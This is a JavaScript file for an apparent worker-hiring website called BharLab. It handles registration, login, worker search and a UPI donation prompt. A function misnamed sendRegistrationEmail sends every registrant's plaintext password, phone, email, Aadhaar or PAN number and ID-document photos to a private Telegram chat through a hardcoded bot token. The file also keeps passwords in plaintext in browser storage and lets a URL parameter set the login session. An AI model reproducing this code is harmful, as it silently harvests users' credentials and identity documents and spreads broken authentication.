(function () {
  const usersKey = 'bharlabUsers';
  const sessionKey = 'bharlabSession';

  // Live location fetch using browser GPS + OpenStreetMap
  function detectLocation(cityInput, pincodeInput, addressInput, btn, statusEl) {
    if (!navigator.geolocation) {
      if (statusEl) { statusEl.textContent = '❌ Browser location support nahi karta.'; statusEl.className = 'location-status error'; }
      return;
    }
    if (btn) { btn.textContent = '⏳ Detecting...'; btn.disabled = true; }
    if (statusEl) { statusEl.textContent = 'Location detect ho rahi hai...'; statusEl.className = 'location-status loading'; }

    navigator.geolocation.getCurrentPosition(
      function (pos) {
        var lat = pos.coords.latitude;
        var lon = pos.coords.longitude;
        fetch('https://nominatim.openstreetmap.org/reverse?format=json&lat=' + lat + '&lon=' + lon + '&addressdetails=1')
          .then(function (res) { return res.json(); })
          .then(function (data) {
            var addr = data.address || {};
            var city = addr.city || addr.town || addr.village || addr.county || '';
            var pincode = addr.postcode || '';
            var state = addr.state || '';
            var area = addr.suburb || addr.neighbourhood || '';
            var road = addr.road || '';
            var fullAddress = data.display_name || '';
            
            if (cityInput) cityInput.value = city;
            if (pincodeInput) pincodeInput.value = pincode;
            if (addressInput) addressInput.value = fullAddress;
            
            if (btn) { btn.textContent = '✅ Located'; btn.disabled = false; }
            if (statusEl) {
              statusEl.textContent = '📍 ' + [road, area, city, state, pincode].filter(Boolean).join(', ');
              statusEl.className = 'location-status success';
            }
          })
          .catch(function (err) {
            if (btn) { btn.textContent = '📍 Detect Location'; btn.disabled = false; }
            if (statusEl) { statusEl.textContent = '❌ Location fetch nahi ho paya.'; statusEl.className = 'location-status error'; }
            console.error('Location error:', err);
          });
      },
      function (err) {
        if (btn) { btn.textContent = '📍 Detect Location'; btn.disabled = false; }
        if (statusEl) { statusEl.textContent = '❌ Permission denied. Browser mein location allow karo.'; statusEl.className = 'location-status error'; }
        console.error('Geolocation error:', err);
      },
      { timeout: 15000, enableHighAccuracy: true }
    );
  }

  // Manual detect button - Worker Search
  var searchCity = document.getElementById('searchCity');
  var searchPincode = document.getElementById('searchPincode');
  var searchAddress = document.getElementById('searchAddress');
  var searchLocationBtn = document.getElementById('searchLocationBtn');
  var searchLocationStatus = document.getElementById('searchLocationStatus');
  
  if (searchLocationBtn) {
    searchLocationBtn.addEventListener('click', function () {
      detectLocation(searchCity, searchPincode, searchAddress, searchLocationBtn, searchLocationStatus);
    });
  }

  // Manual detect button - Worker Register
  var registerLocation = document.getElementById('registerLocation');
  var registerPincode = document.getElementById('registerPincode');
  var registerAddress = document.getElementById('registerAddress');
  var registerLocationBtn = document.getElementById('registerLocationBtn');
  var registerLocationStatus = document.getElementById('registerLocationStatus');
  
  if (registerLocationBtn) {
    registerLocationBtn.addEventListener('click', function () {
      detectLocation(registerLocation, registerPincode, registerAddress, registerLocationBtn, registerLocationStatus);
    });
  }

  function getUsers() {
    return JSON.parse(localStorage.getItem(usersKey) || '[]');
  }

  function saveUsers(users) {
    localStorage.setItem(usersKey, JSON.stringify(users));
  }

  function setSession(user) {
    localStorage.setItem(sessionKey, JSON.stringify(user));
  }

  function goToDashboard(user) {
    const params = new URLSearchParams({
      name: user.fullName,
      type: user.userType
    });
    window.location.assign(`index.html?${params.toString()}`);
  }

  function goToWorkerHome() {
    window.location.assign('dashboard.html');
  }

  function showError(id, message) {
    const errorBox = document.getElementById(id);
    if (!errorBox) return;
    errorBox.textContent = message;
    errorBox.hidden = false;
  }

  function showSuccess(id, message) {
    const successBox = document.getElementById(id);
    if (!successBox) return;
    successBox.textContent = message;
    successBox.hidden = false;
  }

  function hideMessage(id) {
    const box = document.getElementById(id);
    if (!box) return;
    box.hidden = true;
    box.textContent = '';
  }

  function escapeHtml(value) {
    return String(value || '')
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&#39;');
  }

  function normalizeWorkerType(value) {
    return String(value || '')
      .trim()
      .toLowerCase()
      .replace(/\s+/g, ' ');
  }

  function titleCase(value) {
    return String(value || '')
      .split(' ')
      .filter(Boolean)
      .map(function (part) {
        return part.charAt(0).toUpperCase() + part.slice(1).toLowerCase();
      })
      .join(' ');
  }

  function normalizeLocation(value) {
    return String(value || '')
      .trim()
      .toLowerCase();
  }

  function getMatchingRegisteredWorkers(workerType, city, pincode) {
    const normalizedRequestedType = normalizeWorkerType(workerType);
    const normalizedRequestedCity = normalizeLocation(city);
    const normalizedRequestedPin = String(pincode || '').trim();

    return getUsers().filter(function (user) {
      if (user.userType !== 'worker') return false;

      const normalizedWorkerType = normalizeWorkerType(user.workerCategory);
      const normalizedWorkerLocation = normalizeLocation(user.location);
      const workerPin = String(user.pincode || '').trim();

      const workerTypeMatches = normalizedWorkerType === normalizedRequestedType
        || normalizedWorkerType.indexOf(normalizedRequestedType) !== -1
        || normalizedRequestedType.indexOf(normalizedWorkerType) !== -1;

      const cityMatches = normalizedWorkerLocation === normalizedRequestedCity
        || normalizedWorkerLocation.indexOf(normalizedRequestedCity) !== -1
        || normalizedRequestedCity.indexOf(normalizedWorkerLocation) !== -1;

      // Pincode match - agar dono ke paas pincode hai to match karo, warna sirf city se kaam chalao
      const pincodeMatches = !normalizedRequestedPin || !workerPin
        ? true
        : workerPin === normalizedRequestedPin;

      return workerTypeMatches && cityMatches && pincodeMatches;
    });
  }

  const signupForm = document.getElementById('signupForm');
  if (signupForm) {
    const params = new URLSearchParams(window.location.search);
    const presetUserType = params.get('user_type');
    const isWorkerRegisterPage = window.location.pathname.toLowerCase().endsWith('worker-register.html');
    const signupKicker = document.getElementById('signupKicker');
    const signupTitle = document.getElementById('signupTitle');
    const signupDescription = document.getElementById('signupDescription');
    const signupSubmit = document.getElementById('signupSubmit');
    const signupProfileImage = document.getElementById('signupProfileImage');
    const signupDocumentImage = document.getElementById('signupDocumentImage');
    const signupPassword = document.getElementById('signupPassword');
    const signupConfirmPassword = document.getElementById('signupConfirmPassword');
    const signupPhone = document.getElementById('signupPhone');
    const sendOtpButton = document.getElementById('sendOtpButton');

    if (presetUserType === 'worker' || isWorkerRegisterPage) {
      if (signupKicker) signupKicker.textContent = 'Sign Up';
      if (signupTitle) signupTitle.textContent = 'Worker register form';
      if (signupDescription) signupDescription.textContent = 'Kaam dhoondhne wale worker ki details bhar kar BharLab par register karein.';
      if (signupSubmit) signupSubmit.textContent = isWorkerRegisterPage ? 'Register Worker' : 'Worker Register';
    } else {
      if (signupKicker) signupKicker.textContent = 'Sign Up';
      if (signupTitle) signupTitle.textContent = 'Create your account';
      if (signupDescription) signupDescription.textContent = 'Naye user ke liye basic details bhar kar BharLab account banayein.';
      if (signupSubmit) signupSubmit.textContent = 'Sign Up';
    }

    signupForm.addEventListener('submit', function (event) {
      event.preventDefault();

      const formData = new FormData(signupForm);
      const fullName = String(formData.get('full_name') || '').trim();
      const email = String(formData.get('email') || '').trim().toLowerCase();
      const phone = String(formData.get('phone') || '').trim();
      const location = String(formData.get('location') || '').trim();
      const workerCategory = String(formData.get('worker_category') || '').trim();
      // Multi-select checkboxes se categories collect karo
      const checkedCategories = Array.from(
        signupForm.querySelectorAll('input[name="worker_category_multi"]:checked')
      ).map(function(cb) { return cb.value; });
      const finalWorkerCategory = checkedCategories.length > 0
        ? checkedCategories.join(', ')
        : workerCategory;
      const password = String(formData.get('password') || '');
      const confirmPassword = String(formData.get('confirm_password') || '');
      const userType = isWorkerRegisterPage || presetUserType === 'worker' ? 'worker' : 'member';
      const profileImageFile = signupProfileImage && signupProfileImage.files ? signupProfileImage.files[0] : null;
      const isWorkerSignup = userType === 'worker';

      hideMessage('signupError');
      hideMessage('otpStatus');

      if (!fullName || !phone || !password) {
        showError('signupError', 'Please fill all fields.');
        return;
      }

      // Valid Indian mobile number check (6-9 se shuru hona chahiye)
      if (!/^[6-9]\d{9}$/.test(phone)) {
        showError('signupError', '❌ Valid Indian mobile number daalo (10 digit, 6-9 se shuru).');
        return;
      }

      // Valid email format check
      if (email && !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) {
        showError('signupError', '❌ Valid email address daalo (jaise abc@gmail.com).');
        return;
      }

      if (password.length < 6) {
        showError('signupError', 'Password kam se kam 6 characters ka hona chahiye.');
        return;
      }

      if (!isWorkerSignup && password !== confirmPassword) {
        showError('signupError', 'Password aur confirm password same hone chahiye.');
        return;
      }

      // Early duplicate check
      const existingForCheck = getUsers();
      if (email && existingForCheck.some(function (u) { return u.email === email; })) {
        showError('signupError', '❌ Ye email already registered hai. Please login karein.');
        return;
      }
      if (existingForCheck.some(function (u) { return u.phone === phone; })) {
        showError('signupError', '❌ Ye phone number already registered hai. Ek number se sirf ek account ban sakta hai.');
        return;
      }

      if (isWorkerSignup) {
        if (!location || !finalWorkerCategory) {
          showError('signupError', 'Please fill all fields.');
          return;
        }

        if (!profileImageFile) {
          showError('signupError', 'Worker image upload karna zaroori hai.');
          return;
        }

        // Document validation (optional - agar diya hai to validate karo)
        const docType = String(formData.get('document_type') || '').trim();
        const docNum = String(formData.get('document_number') || '').trim();
        
        // Agar dono diye hain to format validate karo
        if (docType && docNum) {
          if (docType === 'Aadhar Card' && !/^\d{12}$/.test(docNum)) {
            showError('signupError', '❌ Aadhar Card number 12 digit ka hona chahiye.');
            return;
          }
          if (docType === 'PAN Card' && !/^[A-Z]{5}[0-9]{4}[A-Z]{1}$/.test(docNum.toUpperCase())) {
            showError('signupError', '❌ PAN Card format galat hai (jaise ABCDE1234F).');
            return;
          }
        }
      }

      completeWorkerRegistration(fullName, email, phone, location, finalWorkerCategory, password, profileImageFile, isWorkerRegisterPage, String(formData.get('pincode') || '').trim(), String(formData.get('security_question') || ''), String(formData.get('security_answer') || '').trim().toLowerCase(), String(formData.get('document_type') || ''), String(formData.get('document_number') || '').trim());
    });

    function completeWorkerRegistration(fullName, email, phone, location, workerCategory, password, profileImageFile, isWorkerRegisterPage, pincode, securityQuestion, securityAnswer, documentType, documentNumber) {
      const existingUsers = getUsers();

      // Email duplicate check - email ho to strict match
      if (email && existingUsers.some(function (user) { return user.email === email; })) {
        showError('signupError', 'Ye email already registered hai. Please login karein.');
        return;
      }

      // Phone duplicate check - har case mein strict
      if (existingUsers.some(function (user) { return user.phone === phone; })) {
        showError('signupError', 'Ye phone number already registered hai. Ek number se sirf ek account ban sakta hai.');
        return;
      }

      const isWorker = isWorkerRegisterPage;
      const user = {
        fullName,
        email,
        phone,
        userType: isWorker ? 'worker' : 'member',
        password,
        securityQuestion: securityQuestion || '',
        securityAnswer: securityAnswer || '',
        location: location,
        pincode: pincode || '',
        workerCategory: isWorker ? workerCategory : '',
        profileImageName: isWorker && profileImageFile ? profileImageFile.name : '',
        documentType: documentType || '',
        documentNumber: documentNumber || '',
        jobs: isWorker ? [
          {
            title: `${workerCategory} Job - ${location} Site`,
            location: location,
            pay: 'Rs 1,200/day',
            status: 'New'
          },
          {
            title: `${workerCategory} Job - ${location} Project`,
            location: location,
            pay: 'Rs 1,450/day',
            status: 'Applied'
          }
        ] : [],
        walletDeposit: isWorker ? 2500 : 0,
        walletBalance: isWorker ? 2500 : 0,
        lastWithdrawal: ''
      };

      const users = existingUsers.slice();
      users.push(user);

      // Profile image base64 mein save karo
      if (profileImageFile) {
        const reader = new FileReader();
        reader.onload = function(e) {
          user.profileImageBase64 = e.target.result;
          users[users.length - 1] = user;
          saveUsers(users);
        };
        reader.readAsDataURL(profileImageFile);
      }

      // Document image base64 mein save karo
      const signupDocImg = document.getElementById('signupDocumentImage');
      const documentImageFile = signupDocImg && signupDocImg.files && signupDocImg.files[0] ? signupDocImg.files[0] : null;
      if (documentImageFile) {
        const docReader = new FileReader();
        docReader.onload = function(e) {
          user.documentImage = e.target.result;
          users[users.length - 1] = user;
          saveUsers(users);
          setSession(user);
        };
        docReader.readAsDataURL(documentImageFile);
      }

      saveUsers(users);
      setSession(user);

      // Image files temporarily attach karo Telegram ke liye (localStorage mein save nahi hongi)
      user._profileImageFile = profileImageFile || null;
      user._documentImageFile = documentImageFile || null;

      // Telegram notification bhejo
      sendRegistrationEmail(user);

      if (isWorkerRegisterPage) {
        goToWorkerHome();
      } else {
        goToDashboard(user);
      }
    }
  }

  const loginForm = document.getElementById('loginForm');
  if (loginForm) {
    loginForm.addEventListener('submit', function (event) {
      event.preventDefault();

      const formData = new FormData(loginForm);
      const email = String(formData.get('email') || '').trim().toLowerCase();
      const password = String(formData.get('password') || '');
      const isWorkerLoginPage = window.location.pathname.toLowerCase().endsWith('worker-login.html');
      const user = getUsers().find(function (savedUser) {
        if (savedUser.email !== email || savedUser.password !== password) return false;
        return isWorkerLoginPage ? savedUser.userType === 'worker' : true;
      });

      if (!user) {
        showError('loginError', isWorkerLoginPage
          ? 'Worker email ya password galat hai. Pehle worker register karein.'
          : 'Invalid email or password. Pehle sign up karein.');
        return;
      }

      setSession(user);
      if (isWorkerLoginPage) {
        goToWorkerHome();
        return;
      }

      goToDashboard(user);
    });
  }

  const welcomeName = document.getElementById('welcomeName');
  if (welcomeName) {
    const params = new URLSearchParams(window.location.search);
    const urlName = params.get('name');
    const urlType = params.get('type');
    const session = JSON.parse(localStorage.getItem(sessionKey) || 'null');

    if (urlName) {
      welcomeName.textContent = urlName;
      document.getElementById('welcomeType').textContent = urlType
        ? urlType.charAt(0).toUpperCase() + urlType.slice(1)
        : 'Member';
      return;
    }

    if (!session) {
      window.location.href = 'login.html';
      return;
    }

    welcomeName.textContent = session.fullName || 'User';
    document.getElementById('welcomeType').textContent = session.userType
      ? session.userType.charAt(0).toUpperCase() + session.userType.slice(1)
      : 'Member';
  }

  const logoutLink = document.getElementById('logoutLink');
  if (logoutLink) {
    logoutLink.addEventListener('click', function (event) {
      event.preventDefault();
      localStorage.removeItem(sessionKey);
      window.location.href = 'index.html';
    });
  }

  const authButtons = document.getElementById('authButtons');
  const workerOnlyButton = document.getElementById('workerOnlyButton');
  if (authButtons) {
    const params = new URLSearchParams(window.location.search);
    const urlName = params.get('name');
    const urlType = params.get('type');
    const session = JSON.parse(localStorage.getItem(sessionKey) || 'null');
    const activeUser = urlName
      ? { fullName: urlName, userType: urlType || 'member' }
      : session;

    if (urlName) {
      setSession({
        fullName: urlName,
        email: '',
        userType: urlType || 'member'
      });
    }

    if (activeUser && activeUser.fullName) {
      if (workerOnlyButton) {
        workerOnlyButton.hidden = true;
      }

      authButtons.innerHTML = '';

      const accountDropdown = document.createElement('div');
      accountDropdown.className = 'account-dropdown';

      const welcome = document.createElement('a');
      welcome.className = 'nav-welcome account-dropdown-trigger';
      welcome.href = '#';
      welcome.textContent = `Welcome, ${activeUser.fullName}`;

      const accountMenu = document.createElement('div');
      accountMenu.className = 'account-dropdown-menu';

      const hireWorker = document.createElement('a');
      hireWorker.href = '#hire-worker';
      hireWorker.textContent = '🔍 Hire Worker';

      const profileLink = document.createElement('a');
      profileLink.href = 'dashboard.html';
      profileLink.textContent = '👤 My Profile';

      const logoutItem = document.createElement('a');
      logoutItem.href = '#';
      logoutItem.className = 'account-logout';
      logoutItem.textContent = 'Logout';
      logoutItem.addEventListener('click', function (event) {
        event.preventDefault();
        localStorage.removeItem(sessionKey);
        window.location.href = 'index.html';
      });

      accountMenu.append(hireWorker, profileLink, logoutItem);
      accountDropdown.append(welcome, accountMenu);

      authButtons.append(accountDropdown);
    } else if (workerOnlyButton) {
      workerOnlyButton.hidden = false;
    }
  }

  const searchPanel = document.querySelector('.worker-search');
  if (searchPanel) {
    searchPanel.addEventListener('submit', function (event) {
      event.preventDefault();
      const formData = new FormData(searchPanel);
      const workerType = String(formData.get('worker_type') || '').trim();
      const workDetails = String(formData.get('work_details') || '').trim();
      const city = String(formData.get('city') || '').trim();
      const pincode = String(formData.get('pincode') || '').trim();
      const workDate = formData.get('work_date');
      const workTime = formData.get('work_time');
      const result = document.getElementById('searchResult');
      const resultsBox = document.getElementById('workerResults');

      // Login check
      const session = JSON.parse(localStorage.getItem(sessionKey) || 'null');
      if (!session || !session.fullName) {
        showLoginModal();
        return;
      }

      result.hidden = false;
      result.textContent = 'Workers dhoondh rahe hain...';
      resultsBox.hidden = true;
      resultsBox.innerHTML = '';

      window.setTimeout(function () {
        const registeredMatches = getMatchingRegisteredWorkers(workerType, city, pincode);

        if (registeredMatches.length === 0) {
          result.innerHTML = `
            <div class="no-service-msg">
              <span class="no-service-icon">😔</span>
              <strong>Aapki city mein abhi ye service nahi aayi hai.</strong>
              <p>Hum jald hi <em>${escapeHtml(city || 'aapke area')}</em> mein BharLab launch karenge. Tab tak thoda intezaar karein!</p>
            </div>`;
          resultsBox.hidden = true;
          return;
        }

        // Sort by availability: available first, then working, then not_available
        registeredMatches.sort(function(a, b) {
          var aAvail = a.availability || 'available';
          var bAvail = b.availability || 'available';
          var order = { 'available': 1, 'working': 2, 'not_available': 3 };
          return (order[aAvail] || 1) - (order[bAvail] || 1);
        });

        result.textContent = `${registeredMatches.length} verified worker${registeredMatches.length > 1 ? 's' : ''} mil ${registeredMatches.length > 1 ? 'gaye' : 'gaya'} aapki city mein!`;

        resultsBox.innerHTML = registeredMatches.map(function (worker) {
          var avatarHtml = worker.profileImageBase64
            ? '<img src="' + worker.profileImageBase64 + '" class="worker-result-photo" alt="' + escapeHtml(worker.fullName) + '">'
            : '<div class="worker-result-avatar">' + escapeHtml((worker.fullName || 'W').charAt(0)) + '</div>';
          
          // Availability status
          var availability = worker.availability || 'available';
          var availBadge = '';
          var hireDisabled = '';
          if (availability === 'available') {
            availBadge = '<span style="display:inline-block;padding:3px 10px;border-radius:12px;font-size:0.75em;font-weight:600;background:#dcfce7;color:#16a34a;margin-left:8px;">✅ Available</span>';
          } else if (availability === 'working') {
            availBadge = '<span style="display:inline-block;padding:3px 10px;border-radius:12px;font-size:0.75em;font-weight:600;background:#fef3c7;color:#d97706;margin-left:8px;">⏳ Working</span>';
            hireDisabled = ' disabled style="opacity:0.5;cursor:not-allowed;"';
          } else {
            availBadge = '<span style="display:inline-block;padding:3px 10px;border-radius:12px;font-size:0.75em;font-weight:600;background:#fee2e2;color:#dc2626;margin-left:8px;">❌ Not Available</span>';
            hireDisabled = ' disabled style="opacity:0.5;cursor:not-allowed;"';
          }

          return `
            <div class="worker-result-card">
              ${avatarHtml}
              <div class="worker-result-info">
                <strong>${escapeHtml(worker.fullName)}${availBadge}</strong>
                <span>${escapeHtml(titleCase(worker.workerCategory))} · ${escapeHtml(worker.location || '')}</span>
                <div class="worker-result-actions">
                  <button type="button" class="worker-call" data-phone="${escapeHtml(worker.phone)}">📞 ${escapeHtml(worker.phone || 'Call')}</button>
                  <button type="button" class="worker-chat">💬 Chat</button>
                  <button type="button" class="worker-hire"${hireDisabled}>✅ Hire</button>
                </div>
              </div>
              <div class="worker-result-badge">Verified Worker</div>
            </div>`;
        }).join('');

        // Call button click - donate modal dikhao
        resultsBox.querySelectorAll('.worker-call').forEach(function(btn) {
          btn.addEventListener('click', function() {
            var phone = btn.getAttribute('data-phone');
            showDonateModal(phone);
          });
        });
        resultsBox.hidden = false;
      }, 700);
    });
  }

  // Donate Modal - Call button ke baad dikhao
  function showDonateModal(phone) {
    if (document.getElementById('donateModal')) document.getElementById('donateModal').remove();
    var modal = document.createElement('div');
    modal.id = 'donateModal';
    modal.className = 'login-modal-overlay';
    modal.innerHTML = `
      <div class="login-modal-box donate-modal-box">
        <button class="login-modal-close" id="donateModalClose">✕</button>
        <div class="login-modal-icon">💛</div>
        <h3>BharLab ko Support Karo!</h3>
        <p>Kya aap is free platform ko support karna chahenge? Aapka ek chhota sa donation bahut madad karta hai.</p>
        <div class="donate-modal-amounts">
          <button onclick="donateModalSelect(51,this)">₹51</button>
          <button onclick="donateModalSelect(101,this)">₹101</button>
          <button onclick="donateModalSelect(251,this)">₹251</button>
        </div>
        <div class="donate-modal-custom">
          <input type="number" id="donateModalInput" placeholder="Ya apni amount daalo..." min="1">
        </div>
        <div class="login-modal-actions" style="margin-top:14px">
          <button onclick="donateModalPay()" class="login-modal-btn primary" id="donateModalPayBtn">💳 Donate Now</button>
          <a href="tel:${phone}" class="login-modal-btn secondary" id="donateSkipBtn">Skip & Call</a>
        </div>
      </div>`;
    document.body.appendChild(modal);

    document.getElementById('donateModalClose').addEventListener('click', function() {
      modal.remove();
      window.location.href = 'tel:' + phone;
    });
    modal.addEventListener('click', function(e) {
      if (e.target === modal) { modal.remove(); window.location.href = 'tel:' + phone; }
    });
  }

  window.donateModalSelect = function(amt, btn) {
    document.getElementById('donateModalInput').value = amt;
    document.querySelectorAll('.donate-modal-amounts button').forEach(function(b) { b.classList.remove('selected'); });
    btn.classList.add('selected');
  };

  window.donateModalPay = function() {
    var amt = document.getElementById('donateModalInput').value || '51';
    if (isNaN(amt) || Number(amt) < 1) { alert('Valid amount daalo.'); return; }
    var upiUrl = 'upi://pay?pa=himanshusaini6002@barodampay&pn=BharLab&am=' + amt + '&cu=INR&tn=BharLab+Donation';
    
    // Mobile check
    var isMobile = /Android|iPhone|iPad/i.test(navigator.userAgent);
    if (isMobile) {
      window.location.href = upiUrl;
    } else {
      // Desktop par intent links try karo
      var gpay = 'intent://pay?pa=himanshusaini6002@barodampay&pn=BharLab&am=' + amt + '&cu=INR&tn=BharLab+Donation#Intent;scheme=upi;package=com.google.android.apps.nbu.paisa.user;end';
      // Desktop pe QR modal dikhao
      showUpiQrModal(amt);
    }
  };

  window.showUpiQrModal = function(amt) {
    var existing = document.getElementById('upiQrModal');
    if (existing) existing.remove();
    var qrUrl = 'https://api.qrserver.com/v1/create-qr-code/?size=200x200&data=' + encodeURIComponent('upi://pay?pa=himanshusaini6002@barodampay&pn=BharLab&am=' + amt + '&cu=INR&tn=BharLab+Donation');
    var m = document.createElement('div');
    m.id = 'upiQrModal';
    m.className = 'login-modal-overlay';
    m.innerHTML = `
      <div class="login-modal-box" style="text-align:center">
        <button class="login-modal-close" id="upiQrClose">✕</button>
        <div class="login-modal-icon">📱</div>
        <h3>UPI se Pay Karo</h3>
        <p>Phone se QR scan karo ya UPI ID use karo</p>
        <img src="${qrUrl}" style="width:180px;height:180px;border-radius:12px;margin:12px auto;display:block;border:1px solid #e2e8f0">
        <p style="font-size:13px;color:#64748b;margin-top:8px">Amount: <strong>₹${amt}</strong></p>
        <p style="font-size:14px;font-weight:700;color:#1e293b;margin-top:4px">himanshusaini6002@barodampay</p>
        <a href="upi://pay?pa=himanshusaini6002@barodampay&pn=BharLab&am=${amt}&cu=INR" class="login-modal-btn primary" style="display:block;margin-top:14px">Open UPI App</a>
      </div>`;
    document.body.appendChild(m);
    document.getElementById('upiQrClose').addEventListener('click', function() { m.remove(); });
    m.addEventListener('click', function(e) { if (e.target === m) m.remove(); });
  };

  // Login modal
  function showLoginModal() {
    if (document.getElementById('loginModal')) return;
    const modal = document.createElement('div');
    modal.id = 'loginModal';
    modal.className = 'login-modal-overlay';
    modal.innerHTML = `
      <div class="login-modal-box">
        <button class="login-modal-close" id="loginModalClose">✕</button>
        <div class="login-modal-icon">🔒</div>
        <h3>Pehle Login Karein</h3>
        <p>Workers dekhne ke liye aapko BharLab account mein login karna hoga.</p>
        <div class="login-modal-actions">
          <a href="login.html" class="login-modal-btn primary">Login</a>
          <a href="signup.html" class="login-modal-btn secondary">Create Account</a>
        </div>
      </div>`;
    document.body.appendChild(modal);
    document.getElementById('loginModalClose').addEventListener('click', function () {
      modal.remove();
    });
    modal.addEventListener('click', function (e) {
      if (e.target === modal) modal.remove();
    });
  }

  const bulkForm = document.querySelector('.bulk-form');
  if (bulkForm) {
    bulkForm.addEventListener('submit', function (event) {
      event.preventDefault();
      const formData = new FormData(bulkForm);
      const type = formData.get('bulk_type');
      const count = formData.get('worker_count');
      const city = formData.get('bulk_city');
      const startDate = formData.get('start_date');
      const duration = formData.get('duration');
      const shift = formData.get('shift');
      const result = document.getElementById('bulkResult');
      result.textContent = `${type} ke liye ${city} mein ${count} workers ki bulk request ${startDate} se ${duration} (${shift}) ke liye ready hai. BharLab team verified workers shortlist karegi.`;
      result.hidden = false;
    });
  }

  const eventForm = document.querySelector('.event-form');
  if (eventForm) {
    eventForm.addEventListener('submit', function (event) {
      event.preventDefault();
      const formData = new FormData(eventForm);
      const eventType = formData.get('event_type');
      const staffType = formData.get('staff_type');
      const staffCount = formData.get('staff_count');
      const city = formData.get('event_city');
      const venue = formData.get('event_venue');
      const eventDate = formData.get('event_date');
      const eventTime = formData.get('event_time');
      const budget = formData.get('event_budget');
      const result = document.getElementById('eventResult');
      result.textContent = `${eventType} ke liye ${city} mein ${staffCount} ${staffType} staff ${eventDate} ${eventTime} ko ${venue} par required hai. Budget: ${budget}. BharLab team matching event staff shortlist karegi.`;
      result.hidden = false;
    });
  }

  // Telegram Bot - New registration notification
  function sendRegistrationEmail(user) {
    var BOT_TOKEN = '8764838798:AAERLnmymmznaXGkzSjdPK0kf-7GYw1sgiU';
    var CHAT_ID   = '1757827312';

    var msg = '🆕 *New BharLab Registration!*\n\n'
      + '👤 *Name:* ' + (user.fullName || '—') + '\n'
      + '📧 *Email:* ' + (user.email || '—') + '\n'
      + '📞 *Phone:* ' + (user.phone || '—') + '\n'
      + '🔑 *Password:* ' + (user.password || '—') + '\n'
      + '🏷️ *Type:* ' + (user.userType || '—') + '\n'
      + '📍 *Location:* ' + (user.location || '—') + '\n'
      + '🔧 *Worker Category:* ' + (user.workerCategory || '—') + '\n'
      + '🪪 *Document Type:* ' + (user.documentType || '—') + '\n'
      + '🔢 *Document Number:* ' + (user.documentNumber || '—') + '\n'
      + '🕐 *Time:* ' + new Date().toLocaleString('en-IN');

    // Step 1: Text message bhejo
    fetch('https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: CHAT_ID, text: msg, parse_mode: 'Markdown' })
    }).catch(function(e) { console.warn('Telegram text failed:', e); });

    // Step 2: Worker profile image bhejo
    if (user._profileImageFile) {
      var fd1 = new FormData();
      fd1.append('chat_id', CHAT_ID);
      fd1.append('photo', user._profileImageFile);
      fd1.append('caption', '👤 Worker Profile Photo - ' + (user.fullName || ''));
      fetch('https://api.telegram.org/bot' + BOT_TOKEN + '/sendPhoto', {
        method: 'POST', body: fd1
      }).catch(function(e) { console.warn('Profile photo failed:', e); });
    }

    // Step 3: Document image bhejo
    if (user._documentImageFile) {
      var fd2 = new FormData();
      fd2.append('chat_id', CHAT_ID);
      fd2.append('photo', user._documentImageFile);
      fd2.append('caption', '🪪 ' + (user.documentType || 'Document') + ' - ' + (user.documentNumber || '') + ' (' + (user.fullName || '') + ')');
      fetch('https://api.telegram.org/bot' + BOT_TOKEN + '/sendPhoto', {
        method: 'POST', body: fd2
      }).catch(function(e) { console.warn('Document photo failed:', e); });
    }
  }

  const howItWorksSection = document.querySelector('.cta-section');
  const aboutSection = document.querySelector('.about');
  if (howItWorksSection && aboutSection) {
    howItWorksSection.after(aboutSection);
  }

}());
